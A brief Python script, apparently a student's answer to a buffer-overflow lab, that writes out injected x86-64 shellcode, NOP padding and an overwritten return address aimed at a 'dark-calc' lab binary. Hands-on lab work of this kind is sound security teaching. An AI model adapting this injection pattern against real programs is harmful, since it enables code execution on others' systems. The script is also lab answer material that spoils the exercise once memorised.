#!/usr/bin/env python3
"""Task 2: build the payload for attack/dark-calc.

TODO: replace the empty payload with the bytes required by the lab.
"""
import sys
import struct
import os

BUF = 0x721000800fd0
OFFSET = 24
GRADE = 0x401a87

shellcode = bytes.fromhex(
    "bf04000000" +
    "48b8" + struct.pack("<Q", GRADE).hex() +
    "ffd0"
)

payload = shellcode
payload += b"\x90" * (OFFSET - len(shellcode))
payload += struct.pack("<Q", BUF)

sys.stdout.buffer.write(payload)
